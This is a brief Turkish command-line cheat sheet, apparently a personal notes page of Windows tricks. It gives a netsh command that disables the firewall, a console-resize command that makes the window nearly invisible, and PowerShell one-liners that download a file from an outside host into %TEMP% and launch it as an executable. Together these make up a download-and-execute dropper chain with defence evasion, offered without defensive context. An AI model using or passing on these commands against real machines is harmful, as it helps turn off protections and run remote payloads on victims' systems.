# Komut Satırının Gücü

## cmd (command shell)

### Windows

+ **Güvenlik duvarını devre dışı bırakma**

`netsh firewall set opmode mode=disable`

+ **Komut satırını boyutlandırma**

`mode con:cols=14 lines=1`


## powershell

+ **Dosya indirme**

`windows + r : powershell (new-object System.Net.WebClient).DownloadFile('http://besimaltinok.com/filename','%TEMP%\yenismi');`

+ **İndirilen dosyayı çalıştırma**

`windows + r : powershell (new-object System.Net.WebClient).DownloadFile('http://besimaltinok.com/filename','%TEMP%\yenismi');Start-Process "%TEMP%\yenismi.exe"`